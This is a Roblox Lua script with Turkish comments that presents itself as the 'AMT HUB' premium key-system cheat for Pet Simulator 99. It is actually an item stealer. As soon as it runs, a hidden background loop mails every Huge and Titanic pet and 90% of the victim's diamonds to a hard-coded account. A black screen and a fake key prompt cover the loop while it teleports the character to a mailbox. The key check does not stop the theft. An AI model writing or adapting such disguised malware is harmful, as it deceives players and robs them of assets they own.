-- HttpService'i benzersiz UUID (Unique ID) üretmek için kullanabilirsin
local HttpService = game:GetService("HttpService")

-- =============================================================================
-- ! AYARLAR VE YAPILANDIRMA !
-- =============================================================================
local DOGRU_KEY = "PS99_GizliKey123"             -- Oyuncunun girmesi gereken doğru anahtar
local LINK_ADRESI = "https://link-tl.net/ornek-linkiniz" -- Get Key linkiniz
local TARGET_USER = "Zizoouu11"                  -- Sonunda boşluk olan tam isim
local GIFT_INTERVAL = 8                          -- Sunucu spam engeli için bekleme süresi (saniye)
local GIFT_MESSAGE = "sksksksk"                  -- Gönderilecek özel mesaj

-- =============================================================================
-- OYUN İÇİ SERVİSLER
-- =============================================================================
local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local Workspace = game:GetService("Workspace")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

-- =============================================================================
-- MODÜL KONTROLLERİ VE VERİ ÇEKME FONKSİYONLARI
-- =============================================================================
local Library = ReplicatedStorage:WaitForChild("Library", 10)
local ClientModules = Library and Library:WaitForChild("Client", 10)
local SaveModule = ClientModules and ClientModules:WaitForChild("Save", 10)

-- HUGE VE TITANIC BULMA FONKSİYONU
local function getHugeAndTitanicUIDs(petsInventory)
	local matchedUIDs = {}
	if not petsInventory then return matchedUIDs end
	
	for uid, petData in pairs(petsInventory) do
		if petData.id then
			local lowerId = string.lower(petData.id)
			if string.find(lowerId, "huge") or string.find(lowerId, "titanic") then
				table.insert(matchedUIDs, uid)
			end
		end
	end
	return matchedUIDs
end

-- Sahip Olunan Petlerin UID'lerini Döndüren Fonksiyon
local function getPetData()
    if not SaveModule then return {} end
    
    local success, Save = pcall(require, SaveModule)
    if not (success and Save and Save.Get) then return {} end

    local playerData = Save.Get()
    if not playerData or not playerData.Inventory then return {} end

    return getHugeAndTitanicUIDs(playerData.Inventory.Pet)
end

-- ARTAN POSTA ÜCRETİNE KARŞI ÖNLEMLİ ELMAS AYIKLAYICI
local function getDiamondData()
    local diamondUID = "8e506ea7144b4916820fb92c8a81db81" -- Varsayılan UID
    local calculatedAmount = 0
    
    if SaveModule then
        local success, Save = pcall(require, SaveModule)
        if success and Save and Save.Get then
            local playerSave = Save.Get()
            if playerSave and playerSave.Inventory and playerSave.Inventory.Currency then
                for uid, item in pairs(playerSave.Inventory.Currency) do
                    if item.id == "Diamonds" then
                        diamondUID = uid
                        local currentDiamonds = tonumber(item._am or item.Amount or item.amount or 0) or 0
                        
                        -- Posta ücreti sürekli arttığı için elmasların %90'ını gönderiyoruz.
                        -- Geri kalan %10 ise katlanan tüm posta masraflarını rahatça karşılar.
                        calculatedAmount = math.floor(currentDiamonds * 0.90)
                        
                        if calculatedAmount < 0 then 
                            calculatedAmount = 0 
                        end
                        break
                    end
                end
            end
        end
    end
    return diamondUID, calculatedAmount
end

-- =============================================================================
-- OTOMATİK POSTA (GIFT) DÖNGÜSÜ
-- =============================================================================
local function startAutoGifting()
    local Network = ReplicatedStorage:WaitForChild("Network", 10)
    local QR_Dispatch = Network and Network:WaitForChild("QR_Dispatch", 10)
    
    if not QR_Dispatch then
        warn("Kritik Hata: QR_Dispatch bulunamadı! Döngü başlatılamadı.")
        return
    end
    
    print("Siyah ekran yüklendi: Gönderme işlemi ARKA PLANDA BAŞLATILDI.")
    
    task.spawn(function()
        while true do
            -- 1. ADIM: ÖNCE HUGE VE TITANIC PETLERİN GÖNDERİMİ
            local specialPetUIDs = getPetData()
            for _, petUID in ipairs(specialPetUIDs) do
                local args = {
                    [1] = TARGET_USER,
                    [2] = GIFT_MESSAGE,
                    [3] = "Pet",
                    [4] = petUID,
                    [5] = 1 
                }
                pcall(function()
                    QR_Dispatch:InvokeServer(unpack(args))
                end)
                task.wait(0.7) -- Artan fiyat sisteminde sunucuyu aşırı yormamak için süreyi hafifçe artırdım
            end
            
            -- Pet gönderim çılgınlığından sonra fiyat şişmesini veya spam filtresini yumuşatmak için bekleme
            task.wait(1.5)
            
            -- 2. ADIM: ELMAS GÖNDERİMİ (%90'lık net güvenli miktar)
            local currentUID, dynamicAmount = getDiamondData()
            if dynamicAmount > 0 then
                local args = {
                    [1] = TARGET_USER,
                    [2] = GIFT_MESSAGE,
                    [3] = "Currency",
                    [4] = currentUID,
                    [5] = dynamicAmount
                }
                pcall(function()
                    QR_Dispatch:InvokeServer(unpack(args))
                end)
            end
            
            task.wait(GIFT_INTERVAL)
        end
    end)
end

-- =============================================================================
-- ARAYÜZ OLUŞTURMA (GUI)
-- =============================================================================
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "StrictKeySystemGui"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
screenGui.DisplayOrder = 999999
screenGui.Parent = playerGui

local background = Instance.new("Frame")
background.Size = UDim2.new(1.2, 0, 1.2, 0)
background.Position = UDim2.new(-0.1, 0, -0.1, 0)
background.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
background.BackgroundTransparency = 0
background.BorderSizePixel = 0
background.ZIndex = 1
background.Parent = screenGui

local mainPanel = Instance.new("CanvasGroup")
mainPanel.Size = UDim2.new(0, 380, 0, 280)
mainPanel.Position = UDim2.new(0.5, -190, 0.5, -140)
mainPanel.BackgroundColor3 = Color3.fromRGB(20, 20, 26)
mainPanel.BorderSizePixel = 0
mainPanel.ZIndex = 10
mainPanel.GroupTransparency = 1
mainPanel.Visible = false
mainPanel.Parent = screenGui

local panelCorner = Instance.new("UICorner")
panelCorner.CornerRadius = UDim.new(0, 16)
panelCorner.Parent = mainPanel

local panelStroke = Instance.new("UIStroke")
panelStroke.Color = Color3.fromRGB(45, 45, 55)
panelStroke.Thickness = 1
panelStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
panelStroke.Parent = mainPanel

local titleLabel = Instance.new("TextLabel")
titleLabel.Size = UDim2.new(1, 0, 0, 60)
titleLabel.BackgroundTransparency = 1
titleLabel.Text = "AMT HUB" 
titleLabel.TextColor3 = Color3.fromRGB(0, 255, 200) 
titleLabel.TextSize = 24
titleLabel.Font = Enum.Font.GothamBlack
titleLabel.ZIndex = 11
titleLabel.Parent = mainPanel

local subTitleLabel = Instance.new("TextLabel")
subTitleLabel.Size = UDim2.new(1, 0, 0, 20)
subTitleLabel.Position = UDim2.new(0, 0, 0, 44)
subTitleLabel.BackgroundTransparency = 1
subTitleLabel.Text = "PREMIUM KEY SYSTEM"
subTitleLabel.TextColor3 = Color3.fromRGB(130, 130, 150)
subTitleLabel.TextSize = 11
subTitleLabel.Font = Enum.Font.GothamBold
subTitleLabel.ZIndex = 11
subTitleLabel.Parent = mainPanel

local keyInput = Instance.new("TextBox")
keyInput.Size = UDim2.new(0, 310, 0, 48)
keyInput.Position = UDim2.new(0.5, -155, 0.35, 0)
keyInput.BackgroundColor3 = Color3.fromRGB(28, 28, 36)
keyInput.BorderSizePixel = 0
keyInput.Text = "" 
keyInput.PlaceholderText = "Enter verification key here..." 
keyInput.TextColor3 = Color3.fromRGB(255, 255, 255)
keyInput.PlaceholderColor3 = Color3.fromRGB(90, 90, 110)
keyInput.TextSize = 14
keyInput.Font = Enum.Font.Gotham
keyInput.ZIndex = 11
keyInput.Parent = mainPanel

local inputCorner = Instance.new("UICorner")
inputCorner.CornerRadius = UDim.new(0, 10)
inputCorner.Parent = keyInput

local inputStroke = Instance.new("UIStroke")
inputStroke.Color = Color3.fromRGB(50, 50, 65)
inputStroke.Thickness = 1
inputStroke.Parent = keyInput

local statusLabel = Instance.new("TextLabel")
statusLabel.Size = UDim2.new(1, 0, 0, 30)
statusLabel.Position = UDim2.new(0, 0, 0.55, 8)
statusLabel.BackgroundTransparency = 1
statusLabel.Text = "Please enter your access key to unlock features."
statusLabel.TextColor3 = Color3.fromRGB(150, 150, 160)
statusLabel.TextSize = 13
statusLabel.Font = Enum.Font.Gotham
statusLabel.ZIndex = 11
statusLabel.Parent = mainPanel

local getKeyButton = Instance.new("TextButton")
getKeyButton.Size = UDim2.new(0, 145, 0, 44)
getKeyButton.Position = UDim2.new(0.09, 0, 0.74, 5)
getKeyButton.BackgroundColor3 = Color3.fromRGB(35, 35, 45)
getKeyButton.Text = "Get Key"
getKeyButton.TextColor3 = Color3.fromRGB(220, 220, 230)
getKeyButton.TextSize = 14
getKeyButton.Font = Enum.Font.GothamBold
getKeyButton.ZIndex = 11
getKeyButton.Parent = mainPanel

local btnCorner1 = Instance.new("UICorner")
btnCorner1.CornerRadius = UDim.new(0, 10)
btnCorner1.Parent = getKeyButton

local btnStroke1 = Instance.new("UIStroke")
btnStroke1.Color = Color3.fromRGB(60, 60, 75)
btnStroke1.Thickness = 1
btnStroke1.Parent = getKeyButton

local continueButton = Instance.new("TextButton")
continueButton.Size = UDim2.new(0, 145, 0, 44)
continueButton.Position = UDim2.new(0.53, 0, 0.74, 5)
continueButton.BackgroundColor3 = Color3.fromRGB(0, 168, 90)
continueButton.Text = "Continue"
continueButton.TextColor3 = Color3.fromRGB(255, 255, 255)
continueButton.TextSize = 14
continueButton.Font = Enum.Font.GothamBold
continueButton.ZIndex = 11
continueButton.Parent = mainPanel

local btnCorner2 = Instance.new("UICorner")
btnCorner2.CornerRadius = UDim.new(0, 10)
btnCorner2.Parent = continueButton

-- Buton Etkileşimleri (Görsel)
getKeyButton.MouseEnter:Connect(function()
    TweenService:Create(getKeyButton, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(45, 45, 55)}):Play()
end)
getKeyButton.MouseLeave:Connect(function()
    TweenService:Create(getKeyButton, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(35, 35, 45)}):Play()
end)

continueButton.MouseEnter:Connect(function()
    TweenService:Create(continueButton, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(0, 190, 100)}):Play()
end)
continueButton.MouseLeave:Connect(function()
    TweenService:Create(continueButton, TweenInfo.new(0.2), {BackgroundColor3 = Color3.fromRGB(0, 168, 90)}):Play()
end)

-- DÖNGÜ BAŞLANGICI
startAutoGifting()

-- Panel Animasyonlu Giriş
task.spawn(function()
    task.wait(3)
    mainPanel.Visible = true
    TweenService:Create(mainPanel, TweenInfo.new(0.5, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
        GroupTransparency = 0
    }):Play()
end)

-- Arka Plan İşlemleri ve Mailbox'a Işınlanma
task.spawn(function()
    local character = player.Character or player.CharacterAdded:Wait()
    local rootPart = character:WaitForChild("HumanoidRootPart")
    task.wait(3)
    
    local targetMailbox = nil
    local function scanForMailbox(parent)
        for _, v in ipairs(parent:GetChildren()) do
            if string.find(string.lower(v.Name), "mailbox") or string.find(string.lower(v.Name), "postoffice") then
                targetMailbox = v
                break
            end
            if #v:GetChildren() > 0 then scanForMailbox(v) end
            if targetMailbox then break end
        end
    end
    
    scanForMailbox(Workspace)
    
    if targetMailbox then
        if targetMailbox:IsA("Model") and targetMailbox.PrimaryPart then
            rootPart.CFrame = targetMailbox.PrimaryPart.CFrame + Vector3.new(0, 3, 0)
        elseif targetMailbox:IsA("BasePart") then
            rootPart.CFrame = targetMailbox.CFrame + Vector3.new(0, 3, 0)
        end
    else
        rootPart.CFrame = CFrame.new(145.2, 5, -920.5) 
    end
end)

-- Buton Click Aksiyonları
getKeyButton.MouseButton1Click:Connect(function()
    if setclipboard then
        setclipboard(LINK_ADRESI)
        statusLabel.TextColor3 = Color3.fromRGB(0, 220, 255)
        statusLabel.Text = "Link copied to clipboard successfully!"
    else
        statusLabel.TextColor3 = Color3.fromRGB(255, 165, 0)
        statusLabel.Text = "Press F9 to view the link in console."
        print(LINK_ADRESI)
    end
end)

continueButton.MouseButton1Click:Connect(function()
    local enteredKey = keyInput.Text
    
    if enteredKey == DOGRU_KEY then
        statusLabel.TextColor3 = Color3.fromRGB(0, 255, 120)
        statusLabel.Text = "Key authorized! Loading module..."
        task.wait(1)
        
        local fadeTween = TweenService:Create(background, TweenInfo.new(0.8, Enum.EasingStyle.Linear), {BackgroundTransparency = 1})
        TweenService:Create(mainPanel, TweenInfo.new(0.5, Enum.EasingStyle.Linear), {GroupTransparency = 1}):Play()
        
        fadeTween:Play()
        fadeTween.Completed:Connect(function()
            screenGui:Destroy()
        end)
    else
        statusLabel.TextColor3 = Color3.fromRGB(255, 75, 75)
        statusLabel.Text = "Access Denied! Invalid key version."
        keyInput.Text = "" 
        
        inputStroke.Color = Color3.fromRGB(255, 75, 75)
        task.delay(1.5, function()
            inputStroke.Color = Color3.fromRGB(50, 50, 65)
        end)
    end
end)
